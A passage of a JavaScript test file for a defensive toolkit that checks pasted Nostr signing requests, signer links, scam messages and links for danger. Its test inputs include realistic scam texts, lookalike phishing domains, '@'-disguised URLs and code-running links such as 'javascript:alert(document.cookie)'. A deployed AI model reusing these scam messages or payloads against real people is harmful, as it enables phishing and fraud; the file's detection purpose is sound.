  assert.match(r.lines.join(' '), /exactly this 1 account/);
});
test('a profile change shows the fields and flags a new lightning address', () => {
  const r = sign({ kind: 0, created_at: 1765900000, tags: [], content: JSON.stringify({ name: 'x', lud16: 'thief@example.com' }) });
  assert.match(JSON.stringify(r.rows), /thief@example.com/);
  assert.match(flagTitles(r), /zaps go/);
});
test('a deletion counts what it deletes', () => {
  const r = sign({ kind: 5, created_at: 1765900000, tags: [['e', 'a'.repeat(64)], ['e', 'b'.repeat(64)]], content: 'oops' });
  assert.match(JSON.stringify(r.rows), /"Events it asks to delete","value":"2"/);
});
test('a relay list shows the relays', () => {
  const r = sign({ kind: 10002, created_at: 1765900000, tags: [['r', 'wss://relay.example', 'write']], content: '' });
  assert.match(JSON.stringify(r.rows), /wss:\/\/relay.example/);
});
test('a plain note is information only and never called safe', () => {
  const r = sign({ kind: 1, created_at: 1765900000, tags: [['t', 'n' + 'ostr']], content: 'gm' });
  assert.strictEqual(r.level, 'info');
  assert.match(r.title, /Short text note/);
  assert.doesNotMatch(r.title + r.lines.join(' '), /\bsafe\b/i);
});
test('hidden code in the content is a red flag', () => {
  const r = sign({ kind: 1, created_at: 1765900000, tags: [], content: 'gm javascript:fetch(1)' });
  assert.strictEqual(r.level, 'high');
  assert.match(flagTitles(r), /In the content: javascript:/);
});
test('an event that would publish a private key is flagged and the key is hidden', () => {
  const r = sign({ kind: 1, created_at: 1765900000, tags: [], content: 'backup ' + NIP19_NSEC });
  assert.match(flagTitles(r), /Would publish a private key/);
  assertNoLeak(r, NIP19_NSEC.slice(5), 'nsec in event');
});
test('reads a NIP-46 sign_event request with the event as a JSON string', () => {
  const inner = JSON.stringify({ kind: 3, created_at: 1765900000, tags: [], content: '' });
  const r = sign({ id: 'abc', method: 'sign_event', params: [inner] });
  assert.match(r.title, /Follow list/);
  assert.match(r.lines.join(' '), /NIP-46/);
  assert.strictEqual(r.level, 'high');
});
test('a NIP-46 decrypt request warns that it reads a private message', () => {
  const r = sign({ id: '1', method: 'nip44_decrypt', params: [NIP19_NPUB_HEX, 'ciphertext'] });
  assert.match(flagTitles(r), /read your private messages/);
});
test('a NIP-46 connect request hides its secret', () => {
  const r = sign({ id: '1', method: 'connect', params: [NIP19_NPUB_HEX, 'connect-secret-123456', 'sign_event:1'] });
  assertNoLeak(r, 'connect-secret-123456', 'connect secret');
});
test('unknown kinds are not guessed', () => {
  const r = sign({ kind: 4242, created_at: 1765900000, tags: [], content: '' });
  assert.match(r.title, /Unknown kind/);
  assert.match(r.lines.join(' '), /will not guess/);
});
test('bad JSON and unrecognised objects return an error, not a guess', () => {
  assert.strictEqual(PasteChecks.explainSigningRequest('{nope').level, 'error');
  assert.strictEqual(sign({ hello: 1 }).level, 'error');
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: remote signer link explainer');
// ---------------------------------------------------------------------------
const SIGNER_PUB = '83f3b2ae6aa368e8275397b9c26cf550101d63ebaab900d19dd4a4429f5ad8f5';

test('decodes a bunker link and flags broad permissions', () => {
  const r = PasteChecks.explainSignerLink('bunker://' + SIGNER_PUB + '?relay=wss://relay.example.com&secret=bunker-secret-987654&perms=sign_event,nip04_decrypt');
  assert.strictEqual(r.level, 'high');
  assert.match(JSON.stringify(r.rows), new RegExp(SIGNER_PUB));
  assert.match(flagTitles(r), /sign any kind/);
  assert.match(flagTitles(r), /read your private messages \(nip04_decrypt\)/);
  assert.match(flagTitles(r), /connection secret/);
  assertNoLeak(r, 'bunker-secret-987654', 'bunker secret');
});
test('decodes the app login example from the NIP-46 docs', () => {
  const link = 'n' + 'ostrconnect://' + SIGNER_PUB + '?relay=wss%3A%2F%2Frelay1.example.com&perms=nip44_encrypt%2Cnip44_decrypt%2Csign_event%3A13%2Csign_event%3A14%2Csign_event%3A1059&name=My+Client&secret=0s8j2djs&relay=wss%3A%2F%2Frelay2.example2.com';
  const r = PasteChecks.explainSignerLink(link);
  const rows = JSON.stringify(r.rows);
  assert.match(rows, /relay1\.example\.com/);
  assert.match(rows, /relay2\.example2\.com/);
  assert.match(rows, /My Client/);
  assert.match(rows, /sign_event:14/);
  assert.doesNotMatch(flagTitles(r), /sign any kind/);
  assert.ok(rows.indexOf('0s8j2djs') === -1, 'the secret must be hidden');
});
test('a kind-limited sign_event to a high impact kind is flagged', () => {
  const r = PasteChecks.explainSignerLink('n' + 'ostrconnect://' + SIGNER_PUB + '?relay=wss://r.example&secret=abc12345&perms=sign_event:3');
  assert.match(flagTitles(r), /high-impact kind \(3/);
});
test('a link with no permissions or a non-https app address gets a caution', () => {
  const r = PasteChecks.explainSignerLink('n' + 'ostrconnect://' + SIGNER_PUB + '?relay=wss://r.example&secret=abc12345&url=http://app.example');
  assert.match(flagTitles(r), /No permissions listed/);
  assert.match(flagTitles(r), /not https/);
});
test('a non signer link is an error', () => {
  assert.strictEqual(PasteChecks.explainSignerLink('https://example.com').level, 'error');
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: page wiring');
// ---------------------------------------------------------------------------
test('homepage has one Paste checks tab with five sub-tools, and loads paste-checks.js before app.js', () => {
  const html = readRoot('index.html');
  assert.match(html, /<a href="#paste-checks" role="tab"[^>]*>Paste checks<\/a>/);
  ['hidden-code', 'key-leak', 'wallet-link', 'signing-request', 'signer-link'].forEach((id) => {
    assert.ok(html.indexOf('id="' + id + '"') !== -1, id);
    assert.ok(html.indexOf('href="#' + id + '"') !== -1, id);
  });
  assert.ok(html.indexOf('src="js/paste-checks.js"') !== -1 && html.indexOf('src="js/paste-checks.js"') < html.indexOf('src="js/app.js"'));
  assert.match(html, /Do not paste your private key/);
});
test('the main tab bar still has exactly six tabs', () => {
  const nav = readRoot('index.html').split('<nav class="wrap tool-nav"')[1].split('</nav>')[0];
  assert.strictEqual((nav.match(/role="tab"/g) || []).length, 6);
});
test('paste-checks.js and app.js use no innerHTML, storage or network calls', () => {
  ['js/paste-checks.js', 'js/app.js'].forEach((file) => {
    // Drop comments and quoted strings: words inside messages, such as "fetch(", are not calls.
    const code = readRoot(file)
      .replace(/\/\*[\s\S]*?\*\//g, '')
      .replace(/'(?:[^'\\\n]|\\.)*'/g, "''")
      .replace(/\/\/.*$/gm, '');
    assert.doesNotMatch(code, /\.innerHTML|outerHTML|insertAdjacentHTML|document\.write/, file);
    assert.doesNotMatch(code, /localStorage|sessionStorage|indexedDB|document\.cookie/, file);
    assert.doesNotMatch(code, /\bfetch\s*\(|XMLHttpRequest|WebSocket|sendBeacon|EventSource/, file);
  });
});
test('every textarea turns off spellcheck so no browser spell service sees pasted text', () => {
  const html = readRoot('index.html');
  const areas = html.match(/<textarea\b[^>]*>/g) || [];
  assert.ok(areas.length >= 8);
  areas.forEach((t) => assert.match(t, /spellcheck="false"/, t));
});

// ---------------------------------------------------------------------------
console.log('\nPaste checks: naming, anchors and 0x keys');
// ---------------------------------------------------------------------------
const ETH_HEX = '67dea2ed018072d675f5415ecfaed7d2597555e202d85b3d65ea4e58d2d92ffa';

test('flags an Ethereum-style 0x + 64 hex key, hidden, at the position of the 0x', () => {
  const r = PasteChecks.findKeys('wallet export\npk 0x' + ETH_HEX);
  assert.strictEqual(r.level, 'high');
  assert.strictEqual(r.found.length, 1);
  assert.strictEqual(r.found[0].type, 'hex0x');
  assert.strictEqual(r.found[0].line, 2);
  assert.strictEqual(r.found[0].column, 4);
  assert.strictEqual(r.found[0].masked, '0x•••• (64 hex characters, hidden)');
  assertNoLeak(r, ETH_HEX, '0x key');
});
test('an unlabelled 0x + 64 hex value is a caution, a labelled transaction hash is ignored', () => {
  const loose = PasteChecks.findKeys('see 0x' + ETH_HEX);
  assert.strictEqual(loose.level, 'caution');
  assertNoLeak(loose, ETH_HEX, '0x value');
  assert.strictEqual(PasteChecks.findKeys('tx hash: 0x' + ETH_HEX).found.length, 0);
});
test('a 0x address (40 hex) is not reported as a key', () => {
  assert.strictEqual(PasteChecks.findKeys('send to 0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed').found.length, 0);
});
test('finds a 0x key written with JSON escapes', () => {
  const r = PasteChecks.findKeys('{"pk":"\\u0030x' + ETH_HEX + '"}');
  assert.strictEqual(r.found.length, 1);
  assert.strictEqual(r.found[0].type, 'hex0x');
  assert.strictEqual(r.level, 'high');
  assertNoLeak(r, ETH_HEX, 'escaped 0x key');
});
test('"private key:" before a hex key counts as labelled', () => {
  assert.strictEqual(PasteChecks.findKeys('Private key: ' + ETH_HEX).level, 'high');
});

test('the tab is called "Paste checks" and the five tools have general names', () => {
  const html = readRoot('index.html');
  assert.match(html, /<a href="#paste-checks" role="tab"[^>]*>Paste checks<\/a>/);
  const panel = html.slice(html.indexOf('<section id="paste-checks"'), html.indexOf('</section>', html.indexOf('<section id="paste-checks"')));
  ['Hidden code checker', 'Private key leak warner', 'Wallet connection link explainer', 'Signing request explainer', 'Remote signer link explainer'].forEach((name) => {
    assert.ok(panel.indexOf('<h3>' + name + '</h3>') !== -1, name);
  });
});
test('new anchors exist for the tab and each tool', () => {
  const html = readRoot('index.html');
  ['paste-checks', 'hidden-code', 'key-leak', 'wallet-link', 'signing-request', 'signer-link'].forEach((id) => {
    assert.ok(html.indexOf('id="' + id + '"') !== -1, id);
    assert.ok(html.indexOf('href="#' + id + '"') !== -1, 'link to ' + id);
  });
});
test('the report page links to the new #paste-checks anchor with the general name', () => {
  const report = readRoot('n' + 'ostr-report/index.html');
  assert.match(report, /<a href="\.\.\/#paste-checks">Paste checks in the Calm in chaos toolkit<\/a>/);
  assert.doesNotMatch(report, /\.\.\/#n[a-z]{4}-tools/);
});

// Visible text only: drop comments, code samples and tags (so ids, hrefs and src are left out).
function visibleText(fragment) {
  return fragment
    .replace(/<!--[\s\S]*?-->/g, ' ')
    .replace(/<code>[\s\S]*?<\/code>/g, ' ')
    .replace(/<[^>]+>/g, ' ');
}
test('the visible text of the Paste checks tab never names the platform, with no exceptions', () => {
  const html = readRoot('index.html');
  const start = html.indexOf('<section id="paste-checks"');
  const panel = html.slice(start, html.indexOf('</section>', start));
  assert.doesNotMatch(visibleText(panel), new RegExp('n' + 'ostr', 'i'));
  const nav = html.split('<nav class="wrap tool-nav"')[1].split('</nav>')[0];
  assert.doesNotMatch(visibleText(nav), new RegExp('n' + 'ostr', 'i'));
});
test('the homepage meta, OG and Twitter descriptions never name the platform', () => {
  const html = readRoot('index.html');
  const metas = [...html.matchAll(/<meta (?:name|property)="(?:description|og:[a-z:]+|twitter:[a-z:]+)" content="([^"]*)"/g)].map((m) => m[1]);
  assert.ok(metas.length >= 6);
  metas.forEach((m) => assert.doesNotMatch(m, new RegExp('n' + 'ostr', 'i'), m));
});
test('result messages never name the platform, with no exceptions', () => {
  const P = '83f3b2ae6aa368e8275397b9c26cf550101d63ebaab900d19dd4a4429f5ad8f5';
  const samples = [
    PasteChecks.findKeys('x ' + NIP19_NSEC), PasteChecks.findKeys('here ' + ETH_HEX), PasteChecks.findKeys('nothing'),
    PasteChecks.inspectNote(JSON.stringify({ kind: 1, content: '<iframe src=x></iframe>', tags: [] })),
    PasteChecks.explainNwc('hello'), PasteChecks.explainNwc('n' + 'ostr+walletconnect://b889ff5b1513b641e2a139f661a661364979c5beee91842f8f0ef42ab558e9d4?relay=wss://r&secret=' + '7'.repeat(64)),
    PasteChecks.explainSigningRequest('{"a":1}'), PasteChecks.explainSigningRequest(JSON.stringify({ kind: 3, tags: [], content: '' })),
    PasteChecks.explainSignerLink('hello'), PasteChecks.explainSignerLink('n' + 'ostrconnect://' + P + '?relay=wss://r'), PasteChecks.explainSignerLink('bunker://' + P + '?relay=wss://r')
  ];
  samples.forEach((r) => {
    const copy = JSON.parse(JSON.stringify(r));
    // Evidence copied from the pasted text is the user's own text.
    const text = JSON.stringify({ title: copy.title, lines: copy.lines, notes: copy.notes, rows: copy.rows, flags: copy.flags.map((f) => ({ title: f.title, why: f.why })) })
      .replace(new RegExp('n' + 'ostr' + '\\+walletconnect:\\/\\/|' + 'n' + 'ostr' + 'connect:\\/\\/', 'gi'), '');
    assert.doesNotMatch(text, new RegExp('n' + 'ostr', 'i'), text.slice(0, 200));
  });
});
test('the README tool list does not brand the checks as PasteChecks', () => {
  const readme = readRoot('README.md');
  const list = readme.slice(readme.indexOf('* **Paste checks.**'), readme.indexOf('* **Seed phrase and signing red flags.**'));
  assert.ok(list.length > 100);
  const withoutCode = list.replace(/\x60[^\x60]*\x60/g, ' ');
  assert.doesNotMatch(withoutCode, new RegExp('n' + 'ostr', 'i'));
});


// ---------------------------------------------------------------------------
console.log('\nShipped files: nothing names the platform');
// ---------------------------------------------------------------------------
test('no shipped file outside the report folder names the platform, except the homepage report card', () => {
  const word = new RegExp('n' + 'ostr', 'i');
  const skipDirs = new Set(['.git', 'node_modules', 'n' + 'ostr-report']);
  const files = [];
  (function walk(dir) {
    fs.readdirSync(path.join(root, dir), { withFileTypes: true }).forEach((e) => {
      const rel = dir ? dir + '/' + e.name : e.name;
      if (e.isDirectory()) { if (!skipDirs.has(e.name)) walk(rel); }
      else files.push(rel);
    });
  })('');
  assert.ok(files.indexOf('index.html') !== -1 && files.indexOf('js/paste-checks.js') !== -1);
  assert.ok(files.indexOf('js/n' + 'ostr.js') === -1, 'old file name still present');
  const allowed = ['href="' + 'n' + 'ostr-report/' + '"', 'When a ' + 'N' + 'ostr' + ' note runs hidden code'];
  const bad = [];
  files.forEach((rel) => {
    if (word.test(rel)) bad.push(rel + ' (file name)');
    if (/\.(png|jpe?g|gif|webp|ico|woff2?)$/i.test(rel)) return;
    let text = fs.readFileSync(path.join(root, rel), 'utf8');
    if (rel === 'index.html') allowed.forEach((a) => { text = text.split(a).join(''); });
    // The sitemap must list the report page at its real address.
    if (rel === 'sitemap.xml') text = text.split('https://promirexy.github.io/calm-in-chaos/' + 'n' + 'ostr-report/').join('');
    // The offline app must save the report page at its real address.
    if (rel === 'sw.js') {
      const cachedReport = "'/calm-in-chaos/" + 'n' + "ostr-report/'";
      text = text.replace(cachedReport, '');
    }
    if (rel === 'tests/run.js') {
      // Only the section that checks the report page may name it.
      const from = text.indexOf("console.log('\\n" + 'N' + 'ostr' + " report page');");
      const to = text.indexOf("console.log('\\nPaste checks: bech32');");
      assert.ok(from !== -1 && to > from, 'report test section markers');
      text = text.slice(0, from) + text.slice(to);
    }
    text.split('\n').forEach((line, i) => { if (word.test(line)) bad.push(rel + ':' + (i + 1) + ': ' + line.trim().slice(0, 120)); });
  });
  assert.deepStrictEqual(bad, []);
  // The homepage card itself must still be there, exactly once each.
  const home = fs.readFileSync(path.join(root, 'index.html'), 'utf8');
  allowed.forEach((a) => assert.strictEqual(home.split(a).length - 1, 1, a));
});
test('the old anchor aliases are gone from the page and from app.js', () => {
  const html = fs.readFileSync(path.join(root, 'index.html'), 'utf8');
  const app = fs.readFileSync(path.join(root, 'js/app.js'), 'utf8');
  assert.doesNotMatch(html, /anchor-alias/);
  assert.doesNotMatch(app, /OLD_ANCHORS/);
});

// ---------------------------------------------------------------------------
console.log('\nScam message checker: everyday scams');
// ---------------------------------------------------------------------------
function flagIds(result) { return result.flags.map((f) => f.id); }

const EVERYDAY_HIGH = {
  'fake delivery text with a customs fee and a link':
    'DHL: Your parcel is on hold due to an unpaid customs fee of $1.99. Please pay within 24 hours to release it: http://dhl-redelivery.top/pay',
  'missed package asking to confirm the address':
    'USPS: We could not deliver your package. Please confirm your address within 24 hours: bit.ly/usps-addr',
  'fake job offer with daily pay, WhatsApp and a registration fee':
    'Hello dear, we are hiring for part-time online jobs. Earn $300 daily by completing simple tasks like liking videos. No experience needed. Contact our HR on WhatsApp. A small registration fee is required to start.',
  'fake bank alert: account suspended, verify now':
    'Dear customer, your bank account has been suspended due to unusual activity. Verify your identity immediately to avoid closure.',
  'fake bank alert asking for the OTP':
    'Your card has been blocked. Please send me the OTP you just received so I can verify your account.',
  'romance scam asking for gift cards':
    'Good morning my dear love. I am stuck at the airport and my card was blocked. Please buy me two Google Play gift cards and send me the codes. I promise to pay you back soon, sweetheart.',
  'romance scam with affection and a money request':
    'I love you so much baby. I need you to buy me Google Play gift cards and send the codes.',
  'impersonation: "mum, this is my new number"':
    'Hey mum, I lost my phone. This is my new number. Can you send me 200?',
  'request for BVN and NIN':
    'Kindly send your BVN and NIN to update your account.',
  'request for card details after a failed payment':
    'Your Netflix payment failed. Update your card details here.'
};
Object.keys(EVERYDAY_HIGH).forEach((name) => {
  test('everyday High risk: ' + name, () => {
    const result = ScamDm.analyzeMessage(EVERYDAY_HIGH[name]);
    assert.strictEqual(result.level, 'High', 'got ' + result.level + ' with score ' + result.score + ' flags ' + flagIds(result));
    assert.ok(result.flags.every((f) => f.why.length > 20 && f.title.length > 5), 'each flag explains itself');
  });
});

test('fake delivery text is labelled as a delivery scam', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage(EVERYDAY_HIGH['fake delivery text with a customs fee and a link'])).includes('fake-delivery'));
});
test('fake job offer is labelled as a job or task scam', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage(EVERYDAY_HIGH['fake job offer with daily pay, WhatsApp and a registration fee'])).includes('fake-job-offer'));
});
test('fake bank alert is labelled as a bank alert', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage(EVERYDAY_HIGH['fake bank alert: account suspended, verify now'])).includes('fake-bank-alert'));
});
test('romance scam is labelled as romance or impersonation', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage(EVERYDAY_HIGH['romance scam asking for gift cards'])).includes('romance-impersonation'));
});
test('OTP request is labelled as asking for codes', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage('Please send me the OTP you just received.')).includes('asks-for-codes'));
});
test('asking for a PIN or password is flagged', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage('Please reply with your card PIN to continue.')).includes('asks-for-codes'));
  assert.ok(flagIds(ScamDm.analyzeMessage('Send us your password so we can check your account.')).includes('asks-for-codes'));
});
test('asking for an SSN or card number is flagged as personal details', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage('Please confirm your SSN and date of birth.')).includes('asks-for-personal-details'));
  assert.ok(flagIds(ScamDm.analyzeMessage('Enter your card number and CVV to reschedule.')).includes('asks-for-personal-details'));
});
test('task scam: liking videos for pay', () => {
  const r = ScamDm.analyzeMessage('Get paid to like videos and rate products. Message me on Telegram to start earning.');
  assert.ok(flagIds(r).includes('fake-job-offer'), flagIds(r).join(','));
});
test('moving to WhatsApp for a private investment chat is flagged', () => {
  const r = ScamDm.analyzeMessage('Let us move to WhatsApp, this app is not private. I have a great investment opportunity for you.');
  assert.notStrictEqual(r.level, 'Low');
});
test('a link that runs code inside a message is flagged', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage('Open this: javascript:alert(1)')).includes('code-or-hidden-links'));
  assert.ok(flagIds(ScamDm.analyzeMessage('See data:text/html,<h1>Login</h1>')).includes('code-or-hidden-links'));
});
test('a link with an @ hiding the real site, or a raw IP, is flagged inside a message', () => {
  assert.ok(flagIds(ScamDm.analyzeMessage('Login here https://paypal.com@evil-site.example/login')).includes('code-or-hidden-links'));
  assert.ok(flagIds(ScamDm.analyzeMessage('Open http://192.0.2.55/verify')).includes('code-or-hidden-links'));
});

const EVERYDAY_CLEAN = [
  'Hi John, please find attached the report for Monday. Let me know your thoughts.',
  'Your OTP for login is 552211. Do not share this code with anyone, including bank staff.',
  'Never share your verification code or PIN with anyone.',
  'Your Amazon order has shipped and will arrive tomorrow.',
  'The delivery fee is 500 naira, payable to the rider on arrival.',
  'Your package was delivered today at 2pm. Thank you for shopping with us.',
  'Happy birthday my love! Dinner is at 7 tonight.',
  'I love you. Can you send me the photos from the party?',
  'We are hiring a frontend developer. Please apply on our careers page.',
  'Hi, are we still meeting for the interview tomorrow at 10am?',
  'Your bank: You spent N5,000 at Shoprite. Balance: N20,000.',
  'Your card ending 1234 was used for a purchase of $45. If this was not you, call the number on the back of your card.',
  'Dear customer, thank you for banking with us. Your statement is ready in the app.',
  'Please update your profile picture.',
  'Can you send me the money you owe me for lunch?',
  'Mum, I am at school, can you pick me up?',
  'Your verification code is 483920. Do not share it with anyone.'
];
EVERYDAY_CLEAN.forEach((msg) => {
  test('everyday Low risk: ' + msg.slice(0, 50), () => {
    const r = ScamDm.analyzeMessage(msg);
    assert.strictEqual(r.level, 'Low', 'got ' + r.level + ' score ' + r.score + ' flags ' + flagIds(r));
  });
});
test('everyday results still carry the "does not mean safe" note and advice covers codes', () => {
  const r = ScamDm.analyzeMessage(EVERYDAY_HIGH['request for BVN and NIN']);
  assert.match(r.note, /does not mean safe/i);
  assert.match(r.advice, /codes/i);
});
test('non-string input does not crash the message checker', () => {
  assert.strictEqual(ScamDm.analyzeMessage(null).empty, true);
  assert.strictEqual(ScamDm.analyzeMessage(undefined).empty, true);
});

// ---------------------------------------------------------------------------
console.log('\nLink checker');
// ---------------------------------------------------------------------------
const LinkCheck = require('../js/linkcheck.js');
function linkIds(r) { return r.flags.map((f) => f.id); }

const LOOKALIKES = ['https://paypa1.com/login', 'http://arnazon.com', 'g00gle.com', 'micros0ft.com', 'whatsapp-verify.com',
  'https://faceb00k.com', 'https://rnicrosoft.com', 'https://paypa1-login.com', 'https://app1e.com', 'https://amaz0n.com'];
LOOKALIKES.forEach((link) => {
  test('lookalike domain is High: ' + link, () => {
    const r = LinkCheck.checkLink(link);
    assert.strictEqual(r.level, 'High', r.level + ' ' + linkIds(r));
    assert.ok(linkIds(r).includes('lookalike-domain'), linkIds(r).join(','));
    assert.match(r.flags.find((f) => f.id === 'lookalike-domain').why, /copy|spelling|glance/i);
  });
});

['https://paypal.secure-login.xyz/signin', 'dhl.track-parcel.top', 'https://whatsapp.com.secure-login.top',
  'https://secure-login.paypal.com.evil.ru/', 'https://accounts.google.com.evil.com', 'https://icloud.com-verify.xyz'].forEach((link) => {
  test('brand name on a different site is High: ' + link, () => {
    const r = LinkCheck.checkLink(link);
    assert.strictEqual(r.level, 'High', r.level + ' ' + linkIds(r));
    assert.ok(linkIds(r).includes('brand-wrong-domain'), linkIds(r).join(','));
  });
});

test('"@" in the link hides the real site, and the real site is reported', () => {
  const r = LinkCheck.checkLink('https://paypal.com@evil.example/login');
  assert.strictEqual(r.level, 'High');
  assert.ok(linkIds(r).includes('at-sign'));
  assert.strictEqual(r.host, 'evil.example');
  assert.ok(r.parts.some((p) => p.label === 'Site the browser would go to' && p.value === 'evil.example'));
});
test('user:password@ before the host is also flagged', () => {
  assert.ok(linkIds(LinkCheck.checkLink('https://user:pass@example.com')).includes('at-sign'));
});
test('an email address (mailto:) is not treated as a hidden site', () => {
  assert.ok(!linkIds(LinkCheck.checkLink('mailto:someone@example.com')).includes('at-sign'));
});

test('punycode lookalike (xn--) is flagged and shown as readable letters', () => {
  const r = LinkCheck.checkLink('https://xn--pypal-4ve.com');
  assert.strictEqual(r.level, 'High');
  assert.ok(linkIds(r).includes('lookalike-chars'));
  assert.ok(r.flags[0].evidence.join(' ').includes('U+0430'));
});
test('Cyrillic lookalike letter is flagged', () => {
  const r = LinkCheck.checkLink('https://\u0430pple.com');
  assert.strictEqual(r.level, 'High');
  assert.ok(linkIds(r).includes('lookalike-chars'));
});
test('Greek omicron lookalike mixed into a Latin name is flagged', () => {
  const r = LinkCheck.checkLink('https://g\u03BFgle.com');
  assert.ok(linkIds(r).includes('lookalike-chars'), linkIds(r).join(','));
});
test('a site name written fully in another language is not called a lookalike', () => {
  ['https://b\u00FCcher.de', 'https://\u043F\u0440\u0438\u043C\u0435\u0440.\u0440\u0444', 'https://xn--e1afmkfd.xn--p1ai'].forEach((link) => {
    const r = LinkCheck.checkLink(link);
    assert.ok(!linkIds(r).includes('lookalike-chars'), link + ' ' + linkIds(r));
    assert.strictEqual(r.level, 'Low');
  });
});
test('invisible zero-width characters are flagged', () => {
  const r = LinkCheck.checkLink('https://example.com/\u200Bhidden');
  assert.ok(linkIds(r).includes('invisible'));
  assert.notStrictEqual(r.level, 'Low');
  assert.ok(linkIds(LinkCheck.checkLink('https://pay\uFEFFpal.com')).includes('invisible'));
});

['bit.ly/3abc', 'https://tinyurl.com/abc', 'https://t.co/abc', 'cutt.ly/abc', 'https://rb.gy/x', 'https://is.gd/x',
  'https://ow.ly/x', 'https://shorturl.at/x', 'Check this https://t.co/abc out'].forEach((link) => {
  test('shortened link is flagged: ' + link, () => {
    const r = LinkCheck.checkLink(link);
    assert.ok(linkIds(r).includes('shortener'), linkIds(r).join(','));
    assert.strictEqual(r.level, 'Medium');
  });
});
test('a shortener name used as a subdomain of another site is not called a shortener', () => {
  assert.ok(!linkIds(LinkCheck.checkLink('https://bit.ly.evil.com')).includes('shortener'));
});

test('raw IPv4 address is flagged', () => {
  const r = LinkCheck.checkLink('http://192.168.0.1/login');
  assert.strictEqual(r.level, 'High');
  assert.ok(linkIds(r).includes('ip-address'));
});
test('raw IPv6 address is flagged', () => {
  ['http://[2001:db8::1]:8080/', 'https://[::1]/'].forEach((link) => {
    assert.ok(linkIds(LinkCheck.checkLink(link)).includes('ip-address'), link);
  });
});
test('IP address written as a plain number or hex is flagged', () => {
  assert.ok(linkIds(LinkCheck.checkLink('https://2130706433/')).includes('ip-address'));
  assert.ok(linkIds(LinkCheck.checkLink('https://0x7f000001')).includes('ip-address'));
});
test('unusual port is flagged, default ports are not', () => {
  assert.ok(linkIds(LinkCheck.checkLink('http://example.com:8443/verify')).includes('odd-port'));
  assert.ok(!linkIds(LinkCheck.checkLink('https://example.com:443/')).includes('odd-port'));
});
test('http login link is flagged more strongly than plain http', () => {
  const login = LinkCheck.checkLink('http://example.com/login');
  assert.ok(linkIds(login).includes('http-login'));
  const plain = LinkCheck.checkLink('http://example.com');
  assert.ok(linkIds(plain).includes('http'));
  assert.strictEqual(plain.level, 'Low');
});

['javascript:alert(1)', 'JAVASCRIPT:alert(1)', '  javascript:alert(document.cookie)  ', 'vbscript:msgbox(1)', 'data:text/html,<h1>hi</h1>'].forEach((link) => {
  test('link that tries to run code or hides a page is High: ' + link.trim(), () => {
    const r = LinkCheck.checkLink(link);
    assert.strictEqual(r.level, 'High');
    assert.ok(linkIds(r).includes('code-link'));
  });
});

test('encoded characters in the site part are flagged', () => {
  assert.ok(linkIds(LinkCheck.checkLink('https://ex%40ample.com')).includes('encoded'));
});

const CLEAN_LINKS = ['https://www.paypal.com/ng/home', 'https://example.com', 'https://accounts.google.com',
  'https://www.amazon.co.uk/gp', 'https://gtbank.com', 'https://login.microsoftonline.com', 'https://bbc.co.uk',
  'https://en.wikipedia.org/wiki/Phishing', 'https://github.com/PROMIREXY/calm-in-chaos',
  'https://promirexy.github.io/calm-in-chaos/', 'https://docs.google.com/document/d/abc', 'https://chat.whatsapp.com/abc',
  'https://wa.me/12345', 'https://google.de', 'https://paypal.com.ng', 'https://apple.com.cn',
  '<https://example.com>.', 'see (https://example.com).'];
CLEAN_LINKS.forEach((link) => {
  test('clean link has no warning signs: ' + link, () => {
    const r = LinkCheck.checkLink(link);
    assert.strictEqual(r.level, 'Low', r.level + ' ' + linkIds(r));
    assert.strictEqual(r.flags.length, 0, linkIds(r).join(','));
  });
});
test('a clean result says it does NOT prove the link is safe, and mentions no live lists', () => {
  const r = LinkCheck.checkLink('https://example.com');
  assert.match(r.note, /does NOT prove a link is safe/);
  assert.match(r.note, /live lists/);
  assert.match(r.advice, /does not prove it is safe/);
});
test('every link result, flagged or not, carries the honest note', () => {
  ['https://paypa1.com', 'bit.ly/x', 'javascript:alert(1)', 'https://example.com'].forEach((link) => {
    assert.match(LinkCheck.checkLink(link).note, /does NOT prove a link is safe/);
  });
});
test('empty input is marked empty', () => {
  assert.strictEqual(LinkCheck.checkLink('   ').empty, true);
  assert.strictEqual(LinkCheck.checkLink('').empty, true);
  assert.strictEqual(LinkCheck.checkLink(null).empty, true);
});
test('text that is not a link is reported as unreadable, not as safe', () => {
  const r = LinkCheck.checkLink('hello world');
  assert.strictEqual(r.level, 'invalid');
  assert.match(r.note, /does NOT prove/);
});
test('uppercase hosts are handled', () => {
  assert.strictEqual(LinkCheck.checkLink('HTTPS://WWW.PAYPAL.COM/').level, 'Low');
  assert.strictEqual(LinkCheck.checkLink('HTTPS://PAYPA1.COM/').level, 'High');
});
test('very long input does not crash', () => {
  const r = LinkCheck.checkLink('https://example.com/' + 'a'.repeat(20000));
  assert.strictEqual(r.level, 'Low');
});
test('flags are sorted with the strongest first', () => {
  const r = LinkCheck.checkLink('http://arnazon.com');
  for (let i = 1; i < r.flags.length; i++) assert.ok(r.flags[i - 1].weight >= r.flags[i].weight);
});

// ---------------------------------------------------------------------------
console.log('\nScam and link checkers: page wiring');
// ---------------------------------------------------------------------------
test('homepage loads linkcheck.js before app.js and keeps the strict CSP and share link', () => {
  const html = readRoot('index.html');
  assert.ok(html.indexOf('src="js/linkcheck.js"') !== -1);
  assert.ok(html.indexOf('src="js/linkcheck.js"') < html.indexOf('src="js/app.js"'));
  assert.match(html, /connect-src 'none'/);
  assert.match(html, /<meta property="og:url" content="https:\/\/promirexy\.github\.io\/calm-in-chaos\/">/);
});
test('the Scam checker tab holds the message checker and the link checker', () => {
  const html = readRoot('index.html');
  assert.match(html, /<a href="#dm-checker" role="tab"[^>]*>Scam checker<\/a>/);
  assert.match(html, /<h3>Scam message checker<\/h3>/);
  assert.match(html, /<h3>Link checker<\/h3>/);
  ['message-check', 'link-checker'].forEach((id) => {
    assert.ok(html.indexOf('id="' + id + '"') !== -1, id);
    assert.ok(html.indexOf('href="#' + id + '"') !== -1, 'link to ' + id);
  });
  ['dm-example-delivery', 'dm-example-job', 'dm-example-bank', 'dm-example-romance'].forEach((id) => {
    assert.ok(html.indexOf('id="' + id + '"') !== -1, id);
  });
  ['link-example-lookalike', 'link-example-brand', 'link-example-short'].forEach((id) => {
